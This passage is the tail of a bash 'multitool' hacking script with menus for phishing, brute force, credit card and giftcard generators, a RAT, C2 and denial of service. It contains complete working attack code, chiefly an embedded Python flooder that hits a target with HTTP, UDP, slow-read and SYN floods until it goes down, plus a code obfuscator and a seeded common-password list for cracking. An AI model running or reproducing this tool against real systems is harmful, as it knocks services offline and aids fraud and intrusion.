  local f; f=$(ask exe "example: ~/Downloads/tool.exe"); [ -f "$f" ] || { pause; return; }
  $PY -m pip install pyinstxtractor -q 2>/dev/null
  $PY -c "import pyinstxtractor;pyinstxtractor.main('$f')" 2>/dev/null || warn "python -m pyinstxtractor '$f'"; pause; }
g_compress(){ panel compress; hint "file path · output is base64 gzip next to it"
  local f; f=$(ask file "example: ~/notes.txt"); [ -f "$f" ] || { pause; return; }
  gzip -c "$f" | base64 -w0 > "$f.b64.gz"; ok "$f.b64.gz"; pause; }
g_protect(){ panel "protect script"; hint "python file · compiles and base64 packs it"
  local f; f=$(ask "python file" "example: ~/script.py"); [ -f "$f" ] || { pause; return; }
  $PY - "$f" "${f%.py}_prot.py" <<'PY'
import sys, marshal, base64, zlib
c=compile(open(sys.argv[1]).read(), sys.argv[1], "exec")
b=base64.b64encode(zlib.compress(marshal.dumps(c))).decode()
open(sys.argv[2],"w").write("import marshal,zlib,base64\nexec(marshal.loads(zlib.decompress(base64.b64decode('%s'))))\n"%b)
PY
  ok "${f%.py}_prot.py"; pause; }
menu_gen(){ while :; do panel generators; hint "nothing here touches the network unless stated"; cat <<EOF
$(item 1 "credit card gen")  $(item 7 "text → image")
$(item 2 "giftcard gen")     $(item 8 "python RAT")
$(item 3 "wallet gen")       $(item 9 "C2 pair")
$(item 4 "ascii art")        $(item 10 "exe → py")
$(item 5 "image → ascii")    $(item 11 "compress file")
$(item 6 "protect script")
EOF
back; prompt; read -r c
case $c in 1)g_cc;;2)g_gift;;3)g_wallet;;4)g_ascii;;5)g_img2ascii;;6)g_protect;;7)g_txt2img;;
 8)g_rat;;9)g_c2;;10)g_exe2py;;11)g_compress;;0)break;;esac; done; }

# ================= UTILS =================
u_cipher(){ panel cipher; hint "text · rot13, atbash and base64 output"; local s; s=$(ask text "example: hello")
  echo -e "  rot13  $(printf '%s' "$s" | tr 'A-Za-z' 'N-ZA-Mn-za-m')"
  echo -e "  atbash $(printf '%s' "$s" | tr 'A-Za-z' 'ZYXWVUTSRQPONMLKJIHGFEDCBAzyxwvutsrqponmlkjihgfedcba')"
  echo -e "  b64    $(printf '%s' "$s" | base64 -w0)"; pause; }
u_pass(){ panel "password gen"; hint "length only · random from a 70 character set"
  local l; l=$(ask "length [20]" "example: 24"); l=${l:-20}
  echo -e "\n  ${W}$(tr -dc 'A-Za-z0-9!@#$%^&*' < /dev/urandom | head -c "$l")${D}"; pause; }
u_selfsec(){ panel "self security"; hint "type the password · checked against the pwned corpus, never sent whole"
  local p; read -rsp "  ${C}▸${D} password: " p; echo
  [ ${#p} -lt 8 ] && bad short || ok "${#p} chars"
  local s; s=$(printf '%s' "$p" | sha1sum | cut -d' ' -f1)
  local r; r=$(CURL -s "https://api.pwnedpasswords.com/range/${s:0:5}" | grep -i "^${s:5}" | cut -d: -f2)
  [ -n "$r" ] && bad "pwned $r×" || ok clean; pause; }
u_pcinfo(){ panel "pc info"; hint "kernel and public ip"; uname -a 2>/dev/null; echo "public: $(CURL -s ifconfig.me)"; pause; }
u_rainbow(){ panel rainbow; hint "wordlist in · md5:word out"
  local wl; wl=$(ask "wordlist [$WL/rockyou_mini.txt]" "blank = built-in list"); wl=${wl:-$WL/rockyou_mini.txt}
  local o="$LOOT/rainbow_$(date +%s).txt"; while read -r w; do echo "$(printf '%s' "$w" | md5sum | cut -d' ' -f1):$w"; done < "$wl" > "$o"
  ok "$(wc -l < "$o") → $o"; pause; }
u_wl(){ panel "wordlist merge"; hint "file path · merged into the shared wordlist and sorted"
  local f; f=$(ask file "example: ~/newlist.txt"); [ -f "$f" ] || { pause; return; }
  cat "$f" >> "$WL/merged.txt"; sort -u "$WL/merged.txt" -o "$WL/merged.txt"; ok "$(wc -l < "$WL/merged.txt") unique"; pause; }
wl_mgr(){ while :; do panel wordlists
  local i=1 f list sel
  list=$(ls -1S "$WL" 2>/dev/null | head -20)
  [ -z "$list" ] && info "none yet"
  while read -r f; do [ -f "$WL/$f" ] || continue
    printf "  ${M}[${W}%s${M}]${D} %-34.34s ${DIM}%s lines${D}\n" "$i" "$f" "$(wc -l < "$WL/$f")"
    i=$((i+1)); done <<< "$list"
  echo; item v "view"; item d "delete"; item u "import from url"; item m "merge files"; item s "dedupe all"; back
  prompt; read -r c
  case $c in
    0) break;;
    v) sel=$(ask "number" "from the list above"); f=$(printf '%s\n' "$list" | sed -n "${sel}p"); [ -n "$f" ] && view_file "$WL/$f";;
    d) sel=$(ask "number" "from the list above"); f=$(printf '%s\n' "$list" | sed -n "${sel}p")
       [ -n "$f" ] && rm -f "$WL/$f" && ok "deleted $f"; pause;;
    u) f=$(ask "url" "example: https://example.com/list.txt"); [ -z "$f" ] && continue
       CURL -fsSL "$f" -o "$WL/import_$(date +%s).txt" && ok imported || bad failed; pause;;
    m) u_wl;;
    s) for f in "$WL"/*; do [ -f "$f" ] && sort -u "$f" -o "$f"; done; ok "deduped"; pause;;
  esac; done; }
u_vpn(){ panel "free proxy fetch"; hint "preview, then optionally save to the proxy list"
  CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | head -30 | sed 's/^/  /'
  local a; a=$(ask "save? y/N" "y = append to proxies.txt"); [ "$a" = y ] && CURL -s "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=5000" | sed 's#^#http://#' >> "$PROXY_LIST"
  pause; }
u_ytdl(){ panel "youtube dl"; need yt-dlp || { pause; return; }; hint "video url · saved into loot"
  yt-dlp -P "$LOOT" "$(ask url "example: https://youtube.com/watch?v=...")"; pause; }
u_backup(){ panel "backup / restore"; hint "1 archives the whole folder · 2 unpacks an archive"
  item 1 backup; item 2 restore; back; local c; read -r -p "$(printf '%b' "  ${C}▸${D} ")" c
  [ "$c" = 1 ] && { tar czf "$LOOT/backup_$(date +%s).tar.gz" -C "$HOME" tr4gix-mt 2>/dev/null; ok "in loot"; }
  [ "$c" = 2 ] && { local f; f=$(ask tar "example: ~/tr4gix-mt/loot/backup_1700.tar.gz"); [ -f "$f" ] && tar xzf "$f" -C "$HOME" && ok restored; }; pause; }
menu_utils(){ while :; do panel utils; cat <<EOF
$(item 1 "cipher")        $(item 5 "rainbow table")
$(item 2 "password gen")  $(item 6 "wordlist merge")
$(item 3 "self security") $(item 7 "free proxy fetch")
$(item 4 "pc info")       $(item 8 "youtube dl")
$(item 9 "backup/restore") $(item 10 "wordlist manager")
EOF
back; prompt; read -r c
case $c in 1)u_cipher;;2)u_pass;;3)u_selfsec;;4)u_pcinfo;;5)u_rainbow;;6)u_wl;;7)u_vpn;;8)u_ytdl;;9)u_backup;;10)wl_mgr;;0)break;;esac; done; }

c_enc(){ panel "encrypt file"; hint "file path then password · aes-256 with sha256 verify header"
  local f; f=$(ask file "example: ~/secret.txt"); [ -f "$f" ] || { pause; return; }
  local p; read -rsp "  ${C}▸${D} password: " p; echo; [ -z "$p" ] && return
  local t; t=$(tmpfile); local h; h=$(sha256sum "$f" | cut -d' ' -f1)
  { echo "TR4GIXv1"; echo "SHA256:$h"; cat "$f"; } > "$t"
  printf '%s' "$p" | openssl enc -aes-256-cbc -pbkdf2 -iter 300000 -salt -in "$t" -out "$f.enc" -pass stdin
  [ -s "$f.enc" ] && ok "$f.enc"; pause; }
c_dec(){ panel "decrypt file"; hint ".enc path then password · hash is verified on output"
  local f; f=$(ask ".enc" "example: ~/secret.txt.enc"); [ -f "$f" ] || { pause; return; }
  local p; read -rsp "  ${C}▸${D} password: " p; echo; local t; t=$(tmpfile)
  printf '%s' "$p" | openssl enc -d -aes-256-cbc -pbkdf2 -iter 300000 -in "$f" -out "$t" -pass stdin 2>/dev/null
  [ "$(head -1 "$t" 2>/dev/null)" = "TR4GIXv1" ] || { bad "wrong password"; pause; return; }
  local want; want=$(sed -n '2p' "$t" | cut -d: -f2); local o="${f%.enc}"; tail -n +3 "$t" > "$o"
  [ "$want" = "$(sha256sum "$o" | cut -d' ' -f1)" ] && ok "$o verified" || { bad corrupt; rm -f "$o"; }; pause; }
menu_crypto(){ while :; do panel crypto; hint "aes-256, 300k iterations · the password is never stored"
  item 1 encrypt; item 2 decrypt; item 3 "seal dossier"; back
  prompt; read -r c; case $c in 1)c_enc;;2)c_dec;;3)dz_seal; pause;;0)break;;esac; done; }

# ================= NETWORK / DOS =================
n_sweep(){ panel sweep; hint "subnet without the last octet · pings 1-254"
  local n; n=$(ask subnet "example: 192.168.1"); for i in $(seq 1 254); do (ping -c1 -W1 "$n.$i" >/dev/null 2>&1 && ok "$n.$i") & done; wait; pause; }
menu_net(){ while :; do panel network; hint "quick and full scans want a host or ip"
  item 1 "auto recon"; item 2 "quick scan"; item 3 "full tcp"; item 4 sweep
  item 5 "background recon"; item 6 "target history"; item 7 "scheduled recon"; back
  prompt; read -r c
  case $c in 1)n_auto;; 2)t=$(ask target "example: 192.168.1.1"); need nmap && nmap -sT -T4 --top-ports 1000 "$t"; pause;;
   3)t=$(ask target "example: 192.168.1.1"); need nmap && nmap -sT -T4 -p- "$t"; pause;; 4)n_sweep;;
   5)bg_recon;;6)tgt_hist;;7)sched_recon;;0)break;; esac; done; }

d_auto(){ panel "auto dos"; hint "url or host:port · http, udp and slow-read layers, stops when it drops"
  local t; t=$(ask target "example: https://mysite.com"); [ -z "$t" ] && return
  local hp=0; case "$t" in http*) hp=1;; *:[0-9]*) hp=1;; esac
  if [ $hp -eq 0 ]; then warn "scanning common ports"; local host; host=$(printf '%s' "$t" | sed 's#.*//##; s#/.*##; s#:.*##')
    local found=""
    for p in 80 443 8080 8443 3000 5000 8000 8888 9000; do
      $PY -c "import socket,sys;s=socket.socket();s.settimeout(2);sys.exit(0 if s.connect_ex(('$host',$p))==0 else 1)" && found="$found $p"
    done
    [ -z "$found" ] && { bad "none open"; pause; return; }
    ok "open:$found"; t="http://$host$(echo $found | awk '{print ":"$1}')"; fi
  local r=no; is_root && r=root
  $PY - "$t" "$r" <<'PY'
import socket, ssl, sys, threading, time, random, os, signal, urllib.parse
T,ROOT=sys.argv[1],sys.argv[2]=="root"; TH=100
CTX=ssl._create_unverified_context(); L=threading.Lock(); S={"h":0,"u":0,"s":0,"e":0}; RUN=True
UA=["Mozilla/5.0 (Linux; Android 13)","Mozilla/5.0 (Windows NT 10.0; Win64; x64)","curl/8.0"]
if T.startswith("http"):
    x=urllib.parse.urlparse(T); H=x.hostname; P=x.port or (443 if x.scheme=="https" else 80); PA=x.path or "/"; TLS=x.scheme=="https"; M="http"
else:
    h,_,p=T.partition(":"); H,P,PA,TLS,M=h,int(p) if p else 80,"/",False,"raw"
def bump(k):
    with L: S[k]+=1
def probe():
    try:
        s=socket.create_connection((H,P),timeout=5)
        if M=="http": s.sendall(f"GET {PA} HTTP/1.0\r\nHost: {H}\r\n\r\n".encode()); s.recv(1)
        s.close(); return True
    except Exception: return False
def hw():
    while RUN:
        try:
            s=socket.create_connection((H,P),timeout=6)
            if TLS: s=CTX.wrap_socket(s,server_hostname=H)
            s.sendall((f"GET {PA}?{random.randint(1,9999999)} HTTP/1.1\r\nHost: {H}\r\nUser-Agent: {random.choice(UA)}\r\nConnection: close\r\n\r\n").encode())
            try: s.recv(512)
            except Exception: pass
            s.close(); bump("h")
        except Exception: bump("e")
def uw():
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
    while RUN:
        try: s.sendto(os.urandom(random.randint(64,1400)),(H,P)); bump("u")
        except Exception: bump("e")
def sw():
    socks=[]
    while RUN:
        try:
            s=socket.create_connection((H,P),timeout=5); s.sendall(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\nHost: {H}\r\n".encode()); socks.append(s)
        except Exception: pass
        if len(socks)>200: socks=socks[-200:]
        for s in socks:
            try: s.send(b"X-a: b\r\n")
            except Exception: pass
        time.sleep(10)
def yw():
    from scapy.all import IP,TCP,send,RandShort
    while RUN:
        try:
            send(IP(dst=H)/TCP(sport=RandShort(),dport=P,flags="S"),count=200,verbose=0)
            with L: S["s"]+=200
        except Exception: bump("e")
def stop(*_):
    global RUN; RUN=False
signal.signal(signal.SIGINT,stop)
print(f"  {H}:{P} · {TH} threads\n")
print("  \033[1;32m[+]\033[0m alive\n" if probe() else "  \033[1;33m[!]\033[0m no answer\n")
for _ in range(TH): threading.Thread(target=hw,daemon=True).start()
for _ in range(8): threading.Thread(target=uw,daemon=True).start()
threading.Thread(target=sw,daemon=True).start()
if ROOT:
    try:
        for _ in range(4): threading.Thread(target=yw,daemon=True).start()
    except Exception: pass
st=time.time(); k=0; tot=0
while RUN:
    time.sleep(1); el=int(time.time()-st)
    with L: tot=S["h"]+S["u"]+S["s"]; e=S["e"]
    print(f"\r  [{el:>4}s] {tot:>7} pkts {tot//max(el,1):>5}/s err {e:<5}",end="",flush=True)
    if el%3==0 and el:
        if probe(): k=0
        else:
            k+=1
            if k>=4: RUN=False; print("\n\n  \033[1;31m██ DOWN ██\033[0m"); break
print(f"\n  {int(time.time()-st)}s — {tot} packets")
PY
  notify "dos finished"; pause; }

# ================= MAIN =================
seed_wl(){ [ -s "$WL/rockyou_mini.txt" ] && return
  printf '%s\n' 123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon 123123 \
    baseball abc123 football monkey letmein 696969 shadow master 666666 qwertyuiop 123321 mustang \
    1234567890 michael 654321 superman 1qaz2wsx 7777777 fuckyou 121212 000000 qazwsx 123qwe killer \
    trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer harley batman andrew tigger \
    sunshine iloveyou charlie robert thomas hockey ranger daniel starwars 112233 george computer \
    michelle jessica pepper 1111 zxcvbn 555555 11111111 131313 freedom 777777 pass maggie 159753 \
    aaaaaa ginger princess joshua cheese amanda summer love ashley nicole chelsea biteme matthew \
    access yankees dallas austin thunder taylor matrix admin admin123 root toor test guest > "$WL/rockyou_mini.txt"; }

startup_gate(){
  local miss=0 t
  for t in curl python3 openssl; do have "$t" || { bad "core dep missing: $t"; miss=$((miss+1)); }; done
  if [ "$miss" -gt 0 ]; then
    warn "$miss core dependency(ies) missing — most features will fail"
    hint "press 1 to open the installer, enter to continue anyway"
    local a; read -r -p "$(printf '%b' "  ${C}▸${D} ")" a
    [ "$a" = 1 ] && install_all
  fi
  if [ ! -f "$BASE/.intro_seen" ]; then : > "$BASE/.intro_seen"; examples; fi
}

main(){ seed_wl; load_plugins; startup_gate
  while :; do
    banner
    echo -e "${M}  ┌─────────────────┬─────────────────┬─────────────────┐${D}"
    echo -e "${M}  │${D} ${M}[${W}1${M}]${D} recon       ${M}│${D} ${M}[${W}7${M}]${D} brute      ${M}│${D} ${M}[${W}13${M}]${D} utils       ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}2${M}]${D} admin/db    ${M}│${D} ${M}[${W}8${M}]${D} web tools  ${M}│${D} ${M}[${W}14${M}]${D} generators  ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}3${M}]${D} grab+diff   ${M}│${D} ${M}[${W}9${M}]${D} osint      ${M}│${D} ${M}[${W}15${M}]${D} EXTRAS      ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}4${M}]${D} audit       ${M}│${D} ${M}[${W}10${M}]${D} dos       ${M}│${D} ${M}[${W}16${M}]${D} settings    ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}5${M}]${D} bypasser    ${M}│${D} ${M}[${W}11${M}]${D} discord   ${M}│${D} ${M}[${W}17${M}]${D} proxies     ${M}│${D}"
    echo -e "${M}  │${D} ${M}[${W}6${M}]${D} phishing    ${M}│${D} ${M}[${W}12${M}]${D} crypto    ${M}│${D} ${M}[${W}18${M}]${D} scope       ${M}│${D}"
    echo -e "${M}  └─────────────────┴─────────────────┴─────────────────┘${D}"
    echo -e "   ${M}[${W}19${M}]${D} batch   ${M}[${W}20${M}]${D} install   ${M}[${W}21${M}]${D} HACKING TOOLS   ${M}[${W}22${M}]${D} plugins"
    echo -e "   ${M}[${W}23${M}]${D} downloads   ${M}[${W}24${M}]${D} SOCIAL   ${M}[${W}25${M}]${D} update   ${M}[${W}?${M}]${D} help   ${M}[${W}0${M}]${D} exit"
    prompt; read -r c || bye
    log "menu:$c"
    case $c in
      1)menu_net;;2)ad_find;;3)panel grab; hint "1 mirrors a site · 2 compares two old grabs"; item 1 "grab site"; item 2 "diff grabs"; read -r -p "$(printf '%b' "  ${C}▸${D} ")" x; [ "$x" = 1 ] && grab_site; [ "$x" = 2 ] && grab_diff;;
      4)menu_audit;;5)link_bypass;;6)menu_phish;;7)menu_brute;;8)menu_web;;9)menu_osint;;
      10)d_auto;;11)menu_discord;;12)menu_crypto;;13)menu_utils;;14)menu_gen;;15)menu_extra;;
      16)settings;;17)proxy_mgr;;18)scope_edit;;19)batch_mode;;20)install_tools;;
      21)menu_hacking_tools;;22)menu_plugins;;23)dl_menu;;24)social;;25)check_update;;
      '?')examples;;0)bye;;
    esac
  done
}
case "${1:-}" in
  -h|--help) sed -n '2,7p' "$0" | sed 's/^# \{0,1\}//'
    echo; echo "usage: multitool.sh [--help|--version|--doctor|--scan host|--dork 'query'|--list-tools]"; exit 0;;
  -v|--version) echo "TR4GIX MULTITOOL v$VERSION"; exit 0;;
  --doctor) doctor; exit 0;;
  --scan) shift; [ -z "${1:-}" ] && { echo "usage: multitool.sh --scan host"; exit 1; }
    seed_wl; n_auto_run "$1"; exit 0;;
  --dork) shift; [ -z "${1:-}" ] && { echo "usage: multitool.sh --dork 'query'"; exit 1; }
    printf '%s\n' "$1" >> "$LOOT/dorks.txt"
    printf 'https://duckduckgo.com/?q=%s\n' "$(printf '%s' "$1" | sed 's/ /+/g')"; exit 0;;
  --list-tools) printf '%s\n' "$HT_DB" | awk -F'|' '{printf "%-10s %-22s %-5s %s\n",$1,$2,$3,$6}'; exit 0;;
esac
main
